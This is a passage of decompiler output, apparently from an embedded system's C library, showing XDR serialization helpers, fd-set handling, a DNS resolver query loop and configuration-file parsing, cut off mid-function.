  uint *puVar6;
  uint uVar7;
  
  iVar2 = (*(code *)PTR_FUN_00468bb8)();
  uVar7 = *param_1;
  if (*(int *)(iVar2 + 0xb4) == 0) {
    iVar3 = (*(code *)PTR_FUN_00468d58)();
    iVar3 = (*(code *)PTR_FUN_00469260)(iVar3 << 2);
    *(int *)(iVar2 + 0xb4) = iVar3;
    if (iVar3 == 0) {
      return;
    }
  }
  iVar3 = (*(code *)PTR_FUN_00468d58)();
  if ((int)uVar7 < iVar3) {
    *(uint **)(uVar7 * 4 + *(int *)(iVar2 + 0xb4)) = param_1;
    if ((int)uVar7 < 0x400) {
      iVar2 = (*(code *)PTR_FUN_00468c0c)();
      puVar6 = (uint *)((uVar7 >> 5) * 4 + iVar2);
      *puVar6 = *puVar6 | 1 << (uVar7 & 0x1f);
    }
    iVar2 = 0;
    do {
      piVar4 = (int *)(*(code *)PTR_FUN_00468c10)();
      puVar1 = PTR_FUN_00468c14;
      iVar3 = *piVar4 + 1;
      if (*piVar4 <= iVar2) {
        *piVar4 = iVar3;
        piVar5 = (int *)(*(code *)puVar1)();
        iVar2 = (*(code *)PTR_FUN_0046906c)(*piVar5,iVar3 * 8);
        *piVar5 = iVar2;
        if (iVar2 == 0) {
          return;
        }
        *(uint *)(*piVar4 * 8 + iVar2 + -8) = uVar7;
        *(undefined2 *)(*piVar4 * 8 + *piVar5 + -4) = 0xc3;
        return;
      }
      piVar4 = (int *)(*(code *)PTR_FUN_00468c14)();
      iVar3 = iVar2 * 8;
      puVar6 = (uint *)(iVar3 + *piVar4);
      iVar2 = iVar2 + 1;
    } while (*puVar6 != 0xffffffff);
    *puVar6 = uVar7;
    *(undefined2 *)(*piVar4 + iVar3 + 4) = 0xc3;
  }
  return;
}

// ---- FUN_00419c50 @ 00419c50 ----

undefined4 FUN_00419c50(int param_1,int param_2)

{
  undefined *puVar1;
  undefined4 *puVar2;
  undefined4 uVar3;
  uint uVar4;
  undefined4 uVar5;
  
  uVar5 = *(undefined4 *)(param_2 + 0x20);
  uVar3 = *(undefined4 *)(param_2 + 0x18);
  *(undefined4 *)(param_1 + 0x10) = *(undefined4 *)(param_2 + 0x1c);
  puVar1 = PTR_DAT_00468e28;
  *(undefined4 *)(param_1 + 0xc) = uVar3;
  *(undefined4 *)(param_1 + 0x14) = uVar5;
  *(undefined4 *)(*(int *)(param_1 + 0x1c) + 0x20) = *(undefined4 *)puVar1;
  uVar4 = *(uint *)(param_1 + 0xc);
  puVar2 = (undefined4 *)(PTR_00468b4c + uVar4 * 4 + 0x4100);
  *(undefined4 *)(*(int *)(param_1 + 0x1c) + 0x28) = 0;
  if (uVar4 < 4) {
    uVar3 = (*(code *)*puVar2)();
    return uVar3;
  }
  return 2;
}

// ---- FUN_00419cd8 @ 00419cd8 ----

undefined4 FUN_00419cd8(int param_1,int param_2)

{
  bool bVar1;
  undefined *puVar2;
  undefined4 *puVar3;
  undefined4 uVar4;
  uint uVar5;
  uint uVar6;
  int iVar7;
  undefined4 uVar8;
  uint uVar9;
  undefined4 *puVar10;
  uint uVar11;
  undefined4 local_38;
  int local_34;
  
  puVar2 = PTR_FUN_004693a0;
  puVar10 = *(undefined4 **)(param_1 + 0x18);
  puVar10[1] = puVar10 + 6;
  puVar10[5] = puVar10 + 0x46;
  uVar11 = *(uint *)(param_2 + 0x20);
  (*(code *)puVar2)(&local_38,*(undefined4 *)(param_2 + 0x1c),uVar11,1);
  puVar3 = (undefined4 *)(**(code **)(local_34 + 0x18))(&local_38,uVar11);
  if (puVar3 == (undefined4 *)0x0) {
    iVar7 = (*(code *)PTR_FUN_00469178)(&local_38,puVar10);
    if (iVar7 != 0) {
LAB_00419e88:
      iVar7 = *(int *)(param_2 + 0x2c);
      if (iVar7 == 0) {
        *(undefined4 *)(*(int *)(param_1 + 0x1c) + 0x20) = 0;
        uVar8 = 0;
        *(undefined4 *)(*(int *)(param_1 + 0x1c) + 0x28) = 0;
      }
      else {
        uVar4 = *(undefined4 *)(param_2 + 0x28);
        *(undefined4 *)(*(int *)(param_1 + 0x1c) + 0x20) = *(undefined4 *)(param_2 + 0x24);
        uVar8 = 0;
        *(undefined4 *)(*(int *)(param_1 + 0x1c) + 0x24) = uVar4;
        *(int *)(*(int *)(param_1 + 0x1c) + 0x28) = iVar7;
      }
      goto LAB_00419ed4;
    }
    local_38 = 2;
    (*(code *)PTR_FUN_00469178)(&local_38,puVar10);
LAB_00419e7c:
    uVar8 = 1;
  }
  else {
    *puVar10 = *puVar3;
    uVar9 = puVar3[1];
    if (uVar9 < 0x100) {
      (*(code *)PTR_FUN_00469090)(puVar10[1],puVar3 + 2,uVar9);
      uVar6 = uVar9 + 3 & 0xfffffffc;
      *(undefined1 *)(puVar10[1] + uVar9) = 0;
      puVar3 = (undefined4 *)((int)(puVar3 + 2) + uVar6);
      puVar10[2] = *puVar3;
      puVar10[3] = puVar3[1];
      uVar9 = puVar3[2];
      puVar3 = puVar3 + 3;
      if (uVar9 < 0x11) {
        uVar5 = 0;
        puVar10[4] = uVar9;
        while( true ) {
          bVar1 = uVar9 <= uVar5;
          iVar7 = uVar5 * 4;
          uVar5 = uVar5 + 1;
          if (bVar1) break;
          uVar8 = *puVar3;
          puVar3 = puVar3 + 1;
          *(undefined4 *)(iVar7 + puVar10[5]) = uVar8;
        }
        if (uVar9 * 4 + uVar6 + 0x14 <= uVar11) goto LAB_00419e88;
        (*(code *)PTR_FUN_00468ee0)(PTR_LAB_00468b50 + 0x28f0,uVar9,uVar6,uVar11);
        goto LAB_00419e7c;
      }
    }
    uVar8 = 1;
  }
LAB_00419ed4:
  if (*(code **)(local_34 + 0x1c) != (code *)0x0) {
    (**(code **)(local_34 + 0x1c))(&local_38);
  }
  return uVar8;
}

// ---- FUN_00419f20 @ 00419f20 ----

void FUN_00419f20(code *param_1)

{
  undefined4 local_20 [6];
  
  local_20[0] = 2;
  (*param_1)(local_20);
  return;
}

// ---- FUN_00419f5c @ 00419f5c ----

uint FUN_00419f5c(int *param_1)

{
  uint uVar1;
  int iVar2;
  code *UNRECOVERED_JUMPTABLE;
  
  iVar2 = *param_1;
  if (iVar2 == 0) {
    UNRECOVERED_JUMPTABLE = *(code **)(param_1[1] + 4);
  }
  else {
    if (iVar2 != 1) {
      return (uint)(iVar2 == 2);
    }
    UNRECOVERED_JUMPTABLE = *(code **)param_1[1];
  }
  uVar1 = (*UNRECOVERED_JUMPTABLE)();
  return uVar1;
}

// ---- FUN_00419fac @ 00419fac ----

undefined4 FUN_00419fac(int *param_1,short *param_2)

{
  undefined4 uVar1;
  int iVar2;
  undefined4 local_10;
  
  iVar2 = *param_1;
  if (iVar2 == 1) {
    iVar2 = (**(code **)param_1[1])(param_1,&local_10);
    if (iVar2 != 0) {
      *param_2 = local_10._2_2_;
      return 1;
    }
  }
  else {
    if (iVar2 == 0) {
      local_10 = (int)*param_2;
      uVar1 = (**(code **)(param_1[1] + 4))();
      return uVar1;
    }
    if (iVar2 == 2) {
      return 1;
    }
  }
  return 0;
}

// ---- thunk_FUN_00419f5c @ 0041a058 ----

void thunk_FUN_00419f5c(void)

{
  (*(code *)PTR_FUN_00468c1c)();
  return;
}

// ---- FUN_0041a074 @ 0041a074 ----

undefined4 FUN_0041a074(int *param_1,undefined4 *param_2)

{
  undefined4 uVar1;
  int iVar2;
  undefined4 local_10 [2];
  
  iVar2 = *param_1;
  if (iVar2 == 1) {
    iVar2 = (**(code **)param_1[1])(param_1,local_10);
    if (iVar2 != 0) {
      *param_2 = local_10[0];
      return 1;
    }
  }
  else {
    if (iVar2 == 0) {
      uVar1 = (**(code **)(param_1[1] + 4))();
      return uVar1;
    }
    if (iVar2 == 2) {
      return 1;
    }
  }
  return 0;
}

// ---- thunk_FUN_0041a074 @ 0041a118 ----

void thunk_FUN_0041a074(void)

{
  (*(code *)PTR_FUN_00468e70)();
  return;
}

// ---- FUN_0041a134 @ 0041a134 ----

bool FUN_0041a134(int *param_1,undefined4 *param_2)

{
  int iVar1;
  undefined4 local_18;
  undefined4 local_14;
  
  iVar1 = *param_1;
  if (iVar1 == 0) {
    local_14 = param_2[1];
    local_18 = *param_2;
    iVar1 = (**(code **)(param_1[1] + 4))(param_1,&local_18);
    if (iVar1 != 0) {
      iVar1 = (**(code **)(param_1[1] + 4))(param_1,&local_14);
      return iVar1 != 0;
    }
  }
  else {
    if (iVar1 != 1) {
      return iVar1 == 2;
    }
    iVar1 = (**(code **)param_1[1])(param_1,&local_18);
    if (iVar1 == 0) {
      return false;
    }
    iVar1 = (**(code **)param_1[1])(param_1,&local_14);
    if (iVar1 != 0) {
      param_2[1] = local_14;
      *param_2 = local_18;
      return true;
    }
  }
  return false;
}

// ---- FUN_0041a240 @ 0041a240 ----

bool FUN_0041a240(int *param_1,undefined4 *param_2)

{
  int iVar1;
  undefined4 local_18;
  undefined4 local_14;
  
  iVar1 = *param_1;
  if (iVar1 == 0) {
    local_14 = param_2[1];
    local_18 = *param_2;
    iVar1 = (**(code **)(param_1[1] + 4))(param_1,&local_18);
    if (iVar1 != 0) {
      iVar1 = (**(code **)(param_1[1] + 4))(param_1,&local_14);
      return iVar1 != 0;
    }
  }
  else {
    if (iVar1 != 1) {
      return iVar1 == 2;
    }
    iVar1 = (**(code **)param_1[1])(param_1,&local_18);
    if (iVar1 == 0) {
      return false;
    }
    iVar1 = (**(code **)param_1[1])(param_1,&local_14);
    if (iVar1 != 0) {
      param_2[1] = local_14;
      *param_2 = local_18;
      return true;
    }
  }
  return false;
}

// ---- thunk_FUN_0041a134 @ 0041a348 ----

void thunk_FUN_0041a134(void)

{
  (*(code *)PTR_FUN_00468c20)();
  return;
}

// ---- FUN_0041a42c @ 0041a42c ----

bool FUN_0041a42c(undefined4 param_1,char *param_2)

{
  int iVar1;
  int local_10 [2];
  
  local_10[0] = (int)*param_2;
  iVar1 = (*(code *)PTR_thunk_FUN_00419f5c_00468c28)(param_1,local_10);
  if (iVar1 != 0) {
    *param_2 = (char)local_10[0];
  }
  return iVar1 != 0;
}

// ---- FUN_0041a48c @ 0041a48c ----

bool FUN_0041a48c(undefined4 param_1,byte *param_2)

{
  int iVar1;
  uint local_10 [2];
  
  local_10[0] = (uint)*param_2;
  iVar1 = (*(code *)PTR_thunk_FUN_0041a074_00468c2c)(param_1,local_10);
  if (iVar1 != 0) {
    *param_2 = (byte)local_10[0];
  }
  return iVar1 != 0;
}

// ---- FUN_0041a4ec @ 0041a4ec ----

undefined4 FUN_0041a4ec(int *param_1,uint *param_2)

{
  undefined4 uVar1;
  int iVar2;
  uint local_10 [2];
  
  iVar2 = *param_1;
  if (iVar2 == 1) {
    iVar2 = (**(code **)param_1[1])(param_1,local_10);
    if (iVar2 != 0) {
      *param_2 = (uint)(local_10[0] != 0);
      return 1;
    }
  }
  else {
    if (iVar2 == 0) {
      local_10[0] = (uint)(*param_2 != 0);
      uVar1 = (**(code **)(param_1[1] + 4))();
      return uVar1;
    }
    if (iVar2 == 2) {
      return 1;
    }
  }
  return 0;
}

// ---- thunk_FUN_00419f5c @ 0041a5a4 ----

void thunk_FUN_00419f5c(void)

{
  (*(code *)PTR_FUN_00468c1c)();
  return;
}

// ---- FUN_0041a5c0 @ 0041a5c0 ----

undefined4 FUN_0041a5c0(int *param_1,undefined4 param_2,uint param_3)

{
  undefined4 uVar1;
  int iVar2;
  undefined *puVar3;
  int iVar4;
  code *UNRECOVERED_JUMPTABLE;
  
  if (param_3 == 0) {
LAB_0041a6c0:
    uVar1 = 1;
  }
  else {
    if ((param_3 & 3) == 0) {
      iVar4 = 0;
    }
    else {
      iVar4 = 4 - (param_3 & 3);
    }
    iVar2 = *param_1;
    if (iVar2 == 1) {
      iVar2 = (**(code **)(param_1[1] + 8))(param_1,param_2,param_3);
      if (iVar2 != 0) {
        if (iVar4 != 0) {
          UNRECOVERED_JUMPTABLE = *(code **)(param_1[1] + 8);
          puVar3 = PTR_00468b48 + -0x23c0;
LAB_0041a6a8:
          uVar1 = (*UNRECOVERED_JUMPTABLE)(param_1,puVar3,iVar4);
          return uVar1;
        }
        goto LAB_0041a6c0;
      }
    }
    else if (iVar2 == 0) {
      iVar2 = (**(code **)(param_1[1] + 0xc))(param_1);
      if (iVar2 != 0) {
        if (iVar4 != 0) {
          UNRECOVERED_JUMPTABLE = *(code **)(param_1[1] + 0xc);
          puVar3 = PTR_LAB_00468b50 + 0x2950;
          goto LAB_0041a6a8;
        }
        goto LAB_0041a6c0;
      }
    }
    else if (iVar2 == 2) {
      return 1;
    }
    uVar1 = 0;
  }
  return uVar1;
}

// ---- FUN_0041a6e0 @ 0041a6e0 ----

undefined4
FUN_0041a6e0(undefined4 param_1,int *param_2,undefined4 param_3,int *param_4,code *param_5)

{
  int *piVar1;
  int iVar2;
  undefined4 uVar3;
  code *UNRECOVERED_JUMPTABLE;
  
  iVar2 = (*(code *)PTR_thunk_FUN_00419f5c_00468efc)();
  if (iVar2 == 0) {
    return 0;
  }
  do {
    piVar1 = param_4 + 1;
    if ((code *)*piVar1 == (code *)0x0) {
      UNRECOVERED_JUMPTABLE = param_5;
      if (param_5 == (code *)0x0) {
        return 0;
      }
      break;
    }
    iVar2 = *param_4;
    param_4 = param_4 + 2;
    UNRECOVERED_JUMPTABLE = (code *)*piVar1;
  } while (iVar2 != *param_2);
  uVar3 = (*UNRECOVERED_JUMPTABLE)(param_1,param_3,0xffffffff);
  return uVar3;
}

// ---- FUN_0041a7c8 @ 0041a7c8 ----

undefined4 FUN_0041a7c8(int *param_1,int *param_2,uint param_3)

{
  undefined4 uVar1;
  int iVar2;
  int iVar3;
  uint local_20 [2];
  
  iVar3 = *param_2;
  if (*param_1 == 0) {
    uVar1 = 0;
joined_r0x0041a824:
    if (iVar3 == 0) {
      return uVar1;
    }
    local_20[0] = (*(code *)PTR_FUN_00468d40)(iVar3);
  }
  else if (*param_1 == 2) {
    uVar1 = 1;
    goto joined_r0x0041a824;
  }
  iVar2 = (*(code *)PTR_thunk_FUN_0041a074_00468c2c)(param_1,local_20);
  if (iVar2 == 0) {
    return 0;
  }
  if (param_3 < local_20[0]) {
LAB_0041a948:
    uVar1 = 0;
  }
  else {
    iVar2 = *param_1;
    if (iVar2 == 1) {
      if (local_20[0] == 0xffffffff) {
        return 1;
      }
      if (iVar3 == 0) {
        iVar3 = (*(code *)PTR_FUN_00469260)();
        *param_2 = iVar3;
        if (iVar3 == 0) {
          (*(code *)PTR_FUN_004691a8)(PTR_LAB_00468b50 + 0x2914,*(undefined4 *)PTR_PTR_00468ef4);
          return 0;
        }
      }
      *(undefined1 *)(iVar3 + local_20[0]) = 0;
    }
    else if (iVar2 != 0) {
      if (iVar2 == 2) {
        (*(code *)PTR_FUN_00468d34)(iVar3);
        *param_2 = 0;
        return 1;
      }
      goto LAB_0041a948;
    }
    uVar1 = (*(code *)PTR_FUN_00468f24)(param_1,iVar3,local_20[0]);
  }
  return uVar1;
}

// ---- FUN_0041a968 @ 0041a968 ----

bool FUN_0041a968(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_FUN_00468c30)(param_1,param_2,0xffffffff);
  return iVar1 != 0;
}

// ---- FUN_0041a9a4 @ 0041a9a4 ----

undefined4 FUN_0041a9a4(int *param_1,int *param_2,uint *param_3,uint param_4)

{
  int iVar1;
  undefined4 uVar2;
  int iVar3;
  uint uVar4;
  
  iVar3 = *param_2;
  iVar1 = (*(code *)PTR_thunk_FUN_0041a074_00468c2c)(param_1,param_3);
  uVar2 = 0;
  if ((iVar1 != 0) && ((uVar4 = *param_3, uVar4 <= param_4 || (uVar2 = 0, *param_1 == 2)))) {
    iVar1 = *param_1;
    if (iVar1 == 1) {
      uVar2 = 1;
      if (uVar4 != 0) {
        if (iVar3 == 0) {
          iVar3 = (*(code *)PTR_FUN_00469260)(uVar4);
          *param_2 = iVar3;
          if (iVar3 == 0) {
            (*(code *)PTR_FUN_004691a8)(PTR_LAB_00468b50 + 0x2930,*(undefined4 *)PTR_PTR_00468ef4);
            return 0;
          }
        }
        goto LAB_0041aa9c;
      }
    }
    else {
      if (iVar1 == 0) {
LAB_0041aa9c:
        uVar2 = (*(code *)PTR_FUN_00468f24)(param_1,iVar3,uVar4);
        return uVar2;
      }
      uVar2 = 0;
      if (iVar1 == 2) {
        if (iVar3 == 0) {
          uVar2 = 1;
        }
        else {
          (*(code *)PTR_FUN_00468d34)(iVar3);
          uVar2 = 1;
          *param_2 = 0;
        }
      }
    }
  }
  return uVar2;
}

// ---- FUN_0041ab18 @ 0041ab18 ----

void FUN_0041ab18(undefined4 param_1,int param_2)

{
  (*(code *)PTR_FUN_00468d64)(param_1,param_2 + 4,param_2,0x400);
  return;
}

// ---- FUN_0041ab40 @ 0041ab40 ----

void FUN_0041ab40(undefined4 *param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined *puVar1;
  
  puVar1 = PTR_00468b4c;
  param_1[5] = param_3;
  *param_1 = param_4;
  param_1[1] = puVar1 + 0x40ac;
  param_1[3] = param_2;
  param_1[4] = param_2;
  return;
}

// ---- FUN_0041ad00 @ 0041ad00 ----

bool FUN_0041ad00(int param_1,undefined4 param_2,uint param_3)

{
  undefined *puVar1;
  uint uVar2;
  
  puVar1 = PTR_FUN_00469090;
  uVar2 = *(uint *)(param_1 + 0x14);
  if (param_3 <= uVar2) {
    *(uint *)(param_1 + 0x14) = uVar2 - param_3;
    (*(code *)puVar1)(*(undefined4 *)(param_1 + 0xc));
    *(uint *)(param_1 + 0xc) = *(int *)(param_1 + 0xc) + param_3;
  }
  return param_3 <= uVar2;
}

// ---- FUN_0041ad78 @ 0041ad78 ----

bool FUN_0041ad78(int param_1,undefined4 param_2,uint param_3)

{
  undefined *puVar1;
  uint uVar2;
  
  puVar1 = PTR_FUN_00469090;
  uVar2 = *(uint *)(param_1 + 0x14);
  if (param_3 <= uVar2) {
    *(uint *)(param_1 + 0x14) = uVar2 - param_3;
    (*(code *)puVar1)(param_2,*(undefined4 *)(param_1 + 0xc));
    *(uint *)(param_1 + 0xc) = *(int *)(param_1 + 0xc) + param_3;
  }
  return param_3 <= uVar2;
}

// ---- FUN_0041ae00 @ 0041ae00 ----

int FUN_0041ae00(char *param_1,int param_2,int param_3,int param_4,int *param_5,undefined4 *param_6)

{
  bool bVar1;
  undefined *puVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  int *piVar8;
  undefined4 *puVar9;
  int iVar10;
  undefined4 uVar11;
  uint uVar12;
  int iVar13;
  int local_e0;
  undefined2 local_dc;
  int local_d8;
  int local_d4;
  undefined4 local_d0;
  undefined1 auStack_cc [16];
  short local_bc [2];
  undefined4 local_b8;
  undefined1 auStack_b4 [20];
  undefined4 local_a0;
  int local_9c;
  int local_90;
  undefined4 local_8c;
  undefined4 local_84;
  undefined4 local_80;
  undefined4 local_7c;
  uint local_78;
  int local_74;
  int local_68;
  undefined4 local_64;
  int local_5c;
  int local_58;
  int local_54;
  int local_48;
  uint local_44;
  uint local_40;
  uint local_3c;
  int local_38;
  int local_34;
  int local_30;
  
  iVar3 = (*(code *)PTR_FUN_00469260)(0x200);
  local_30 = (*(code *)PTR_FUN_00469260)(0x401);
  if ((((iVar3 == 0) || (local_30 == 0)) || (param_3 == 0)) || (*param_1 == '\0')) {
    local_34 = -1;
    iVar4 = -1;
    uVar12 = 0xffffffff;
LAB_0041b6f8:
    local_40 = uVar12;
    puVar9 = (undefined4 *)(*(code *)PTR_FUN_00469094)();
    uVar11 = 0xffffffff;
LAB_0041b710:
    *puVar9 = uVar11;
    if (local_34 != -1) {
      (*(code *)PTR_FUN_00468b68)(local_34);
    }
    (*(code *)PTR_FUN_00468d34)(local_30);
    (*(code *)PTR_FUN_00468d34)(iVar3);
    puVar2 = PTR_00468b48;
    if (iVar4 != -1) {
      (*(code *)PTR_FUN_00468fdc)(auStack_cc,PTR_FUN_00469164,PTR_00468b48 + -0x23b0);
      (*(code *)PTR_FUN_0046934c)(puVar2 + -0x23b0);
      puVar2 = PTR_FUN_00469214;
      *(int *)(PTR_00468b48 + -0x2398) = iVar4;
      *(short *)(PTR_00468b48 + -0x7520) = (short)local_40;
      (*(code *)puVar2)(auStack_cc,1);
    }
    return -1;
  }
  iVar4 = (*(code *)PTR_FUN_00468d40)(param_1);
  puVar2 = PTR_00468b48;
  local_44 = (uint)(param_1[iVar4 + -1] == '.');
  (*(code *)PTR_FUN_00468fdc)(auStack_cc,PTR_FUN_00469164,PTR_00468b48 + -0x23b0);
  (*(code *)PTR_FUN_0046934c)(puVar2 + -0x23b0);
  iVar4 = *(int *)(PTR_00468b48 + -0x2398) % param_3;
  if (param_3 == 0) {
    trap(0x1c00);
  }
  uVar12 = (uint)*(ushort *)(PTR_00468b48 + -0x7520);
  (*(code *)PTR_FUN_00469214)(auStack_cc,1);
  local_34 = -1;
  local_3c = 0;
LAB_0041b6cc:
  iVar13 = -1;
LAB_0041b6d0:
  while( true ) {
    while( true ) {
      if (2 < local_3c) goto LAB_0041b6f8;
      if (local_34 != -1) {
        (*(code *)PTR_FUN_00468b68)(local_34);
      }
      (*(code *)PTR_FUN_00469208)(iVar3,0,0x200);
      (*(code *)PTR_FUN_00469208)(&local_78,0,0x30);
      uVar12 = uVar12 + 1 & 0xffff;
      local_64 = 1;
      local_58 = 1;
      local_78 = uVar12;
      iVar5 = (*(code *)PTR_FUN_00469364)(&local_78,iVar3,0x200);
      if (iVar5 < 0) goto LAB_0041b6f8;
      (*(code *)PTR_FUN_00468b74)(local_30,param_1,0x401);
      (*(code *)PTR_FUN_00468fdc)(auStack_cc,PTR_FUN_00469164,PTR_DAT_0046914c);
      (*(code *)PTR_FUN_0046934c)(PTR_DAT_0046914c);
      uVar11 = *(undefined4 *)(iVar4 * 4 + param_4);
      if ((-1 < iVar13) && (iVar13 < *(int *)PTR_DAT_00468e6c)) {
        (*(code *)PTR_FUN_00469360)(local_30,PTR_LAB_00468b50 + 0x2960,0x401);
        (*(code *)PTR_FUN_00469360)(local_30,*(undefined4 *)(PTR_DAT_004691f4 + iVar13 * 4),0x401);
      }
      (*(code *)PTR_FUN_00469214)(auStack_cc,1);
      local_d0 = 1;
      local_d8 = local_30;
      local_d4 = param_2;
      iVar6 = (*(code *)PTR_FUN_0046936c)(&local_d8,iVar3 + iVar5,0x200 - iVar5);
      if (iVar6 < 0) goto LAB_0041b6f8;
      local_bc[0] = 2;
      iVar7 = (*(code *)PTR_FUN_00468f34)(10,uVar11,auStack_b4);
      if (0 < iVar7) {
        local_bc[0] = 10;
      }
      if (local_bc[0] == 10) {
        local_bc[1] = 0x35;
      }
      else {
        local_bc[1] = 0x35;
        local_b8 = (*(code *)PTR_FUN_00468d90)(uVar11);
      }
      local_34 = (*(code *)PTR_FUN_00468bd4)(local_bc[0],1,0x11);
      if (-1 < local_34) break;
      local_3c = local_3c + 1;
    }
    iVar7 = (*(code *)PTR_FUN_00468c34)(local_34,local_bc,0x1c);
    if (-1 < iVar7) break;
    piVar8 = (int *)(*(code *)PTR_FUN_00468e48)();
    if (*piVar8 == 0x80) goto LAB_0041b69c;
    local_3c = local_3c + 1;
  }
  (*(code *)PTR_FUN_00468c38)(local_34,iVar3,iVar5 + iVar6,0);
  local_dc = 1;
  local_e0 = local_34;
  iVar5 = (*(code *)PTR_FUN_00468be4)(&local_e0,1,10000);
  if (iVar5 < 1) goto LAB_0041b69c;
  iVar5 = (*(code *)PTR_FUN_00468c3c)(local_34,iVar3,0x200,0);
  if (0xb < iVar5) {
    (*(code *)PTR_FUN_0046909c)(iVar3,&local_78);
    local_40 = local_78;
    if ((local_78 == uVar12) && (local_74 != 0)) {
      if (local_5c != 3) {
        if (local_5c != 0) goto LAB_0041b630;
        iVar6 = 0;
        if (0 < local_54) {
          iVar7 = 0xc;
          while (bVar1 = iVar6 < local_58, iVar6 = iVar6 + 1, bVar1) {
            iVar10 = (*(code *)PTR_FUN_0046938c)(iVar3,iVar7);
            iVar7 = iVar7 + iVar10;
          }
          iVar6 = 0;
          local_38 = 1;
          do {
            if ((local_54 <= iVar6) || (iVar5 <= iVar7)) {
LAB_0041b564:
              (*(code *)PTR_FUN_00468b68)(local_34);
              if (param_5 == (int *)0x0) {
                (*(code *)PTR_FUN_00468d34)(iVar3);
              }
              else {
                *param_5 = iVar3;
              }
              (*(code *)PTR_FUN_00468d34)(local_30);
              puVar2 = PTR_00468b48;
              (*(code *)PTR_FUN_00468fdc)(auStack_cc,PTR_FUN_00469164,PTR_00468b48 + -0x23b0);
              (*(code *)PTR_FUN_0046934c)(puVar2 + -0x23b0);
              puVar2 = PTR_FUN_00469214;
              *(int *)(PTR_00468b48 + -0x2398) = iVar4;
              *(short *)(PTR_00468b48 + -0x7520) = (short)local_40;
              (*(code *)puVar2)(auStack_cc,1);
              return iVar5;
            }
            local_48 = (*(code *)PTR_FUN_00468ef8)(iVar3,iVar7,iVar5,&local_a0);
            if (local_48 < 0) {
              if ((iVar6 != 0) && (local_68 != 0)) goto LAB_0041b564;
              goto LAB_0041b630;
            }
            if (local_38 == 0) {
              (*(code *)PTR_FUN_00468d34)(local_a0,&local_a0);
              if (local_9c == param_2) {
                if (param_6[4] != local_90) goto LAB_0041b61c;
                (*(code *)PTR_FUN_00469090)(param_6[4] * param_6[9] + param_6[7],local_8c);
                param_6[9] = param_6[9] + 1;
              }
            }
            else {
              local_80 = param_6[8];
              local_7c = param_6[9];
              local_84 = param_6[7];
              (*(code *)PTR_FUN_00469090)(param_6,&local_a0,0x28);
              if ((param_6[1] != 0x18) &&
                 ((param_6[7] == 0 || ((param_2 != 1 && (param_2 != 0x1c)))))) goto LAB_0041b564;
              if (param_6[1] == param_2) {
                iVar10 = (local_54 - iVar6) + -1;
                param_6[9] = iVar10;
                if ((uint)param_6[8] < (uint)((param_6[4] + 4) * iVar10)) goto LAB_0041b564;
                local_38 = 0;
                param_6[9] = 0;
              }
              else {
                (*(code *)PTR_FUN_00468d34)(*param_6);
              }
            }
            iVar6 = iVar6 + 1;
            iVar7 = iVar7 + local_48;
          } while( true );
        }
        puVar9 = (undefined4 *)(*(code *)PTR_FUN_00469094)();
        uVar11 = 4;
        goto LAB_0041b710;
      }
      if (local_44 == 0) {
        (*(code *)PTR_FUN_00468fdc)(auStack_cc,PTR_FUN_00469164,PTR_DAT_0046914c);
        (*(code *)PTR_FUN_0046934c)(PTR_DAT_0046914c);
        bVar1 = iVar13 < *(int *)PTR_DAT_00468e6c + -1;
        (*(code *)PTR_FUN_00469214)(auStack_cc,1);
        iVar13 = iVar13 + 1;
        uVar12 = local_40;
        if (bVar1) goto LAB_0041b6d0;
      }
      puVar9 = (undefined4 *)(*(code *)PTR_FUN_00469094)();
      uVar11 = 1;
      goto LAB_0041b710;
    }
  }
  goto LAB_0041b630;
LAB_0041b61c:
  (*(code *)PTR_FUN_00468d34)(*param_6);
LAB_0041b630:
  if (local_44 == 0) {
    (*(code *)PTR_FUN_00468fdc)(auStack_cc,PTR_FUN_00469164,PTR_DAT_0046914c);
    (*(code *)PTR_FUN_0046934c)(PTR_DAT_0046914c);
    bVar1 = iVar13 < *(int *)PTR_DAT_00468e6c + -1;
    (*(code *)PTR_FUN_00469214)(auStack_cc,1);
    iVar13 = iVar13 + 1;
    if (bVar1) goto LAB_0041b6d0;
  }
LAB_0041b69c:
  iVar4 = (iVar4 + 1) % param_3;
  if (param_3 == 0) {
    trap(0x1c00);
  }
  iVar13 = -1;
  if (iVar4 == 0) goto code_r0x0041b6bc;
  goto LAB_0041b6d0;
code_r0x0041b6bc:
  local_3c = local_3c + 1;
  goto LAB_0041b6cc;
}

// ---- FUN_0041b810 @ 0041b810 ----

void FUN_0041b810(void)

{
  undefined *puVar1;
  undefined *puVar2;
  undefined *puVar3;
  char *pcVar4;
  int iVar5;
  int iVar6;
  undefined4 uVar7;
  undefined4 uVar8;
  int iVar9;
  undefined4 *puVar10;
  char *pcVar11;
  int iVar12;
  undefined1 auStack_c8 [16];
  undefined4 local_b8 [5];
  char local_a4 [132];
  
  (*(code *)PTR_FUN_00468fdc)(auStack_c8,PTR_FUN_00469164,PTR_DAT_0046914c);
  (*(code *)PTR_FUN_0046934c)(PTR_DAT_0046914c);
  puVar1 = PTR_LAB_00468b50;
  if (*(int *)PTR_DAT_00468e94 < 1) {
    iVar5 = (*(code *)PTR_FUN_00468c40)(PTR_LAB_00468b50 + 0x2964,PTR_LAB_00468b50 + 0x87c);
    if ((iVar5 == 0) &&
       (iVar5 = (*(code *)PTR_FUN_00468c40)(PTR_LAB_00468b50 + 0x2978,puVar1 + 0x87c), iVar5 == 0))
    {
      puVar10 = (undefined4 *)(*(code *)PTR_FUN_00469094)();
      *puVar10 = 3;
    }
    else {
LAB_0041bb54:
      iVar9 = (*(code *)PTR_FUN_00468c44)(local_a4,0x80,iVar5);
      pcVar4 = local_a4;
      if (iVar9 != 0) {
        do {
          pcVar11 = pcVar4;
          iVar9 = (int)*pcVar11;
          if (iVar9 == 0) goto LAB_0041bb54;
          pcVar4 = pcVar11 + 1;
        } while ((*(ushort *)(iVar9 * 2 + *(int *)PTR_PTR_004693cc) & 0x20) != 0);
        if ((iVar9 != 10) && (iVar9 != 0x23)) {
          for (iVar9 = 0; (uVar8 = local_b8[0], *pcVar11 != '\0' && (iVar9 < 5)); iVar9 = iVar9 + 1)
          {
            iVar6 = *(int *)PTR_PTR_004693cc;
            local_b8[iVar9] = pcVar11;
            pcVar4 = pcVar11;
            do {
              pcVar11 = pcVar4;
              iVar12 = (int)*pcVar11;
              if ((iVar12 == 0) || ((*(ushort *)(iVar12 * 2 + iVar6) & 0x20) != 0)) break;
              pcVar4 = pcVar11 + 1;
            } while (iVar12 != 10);
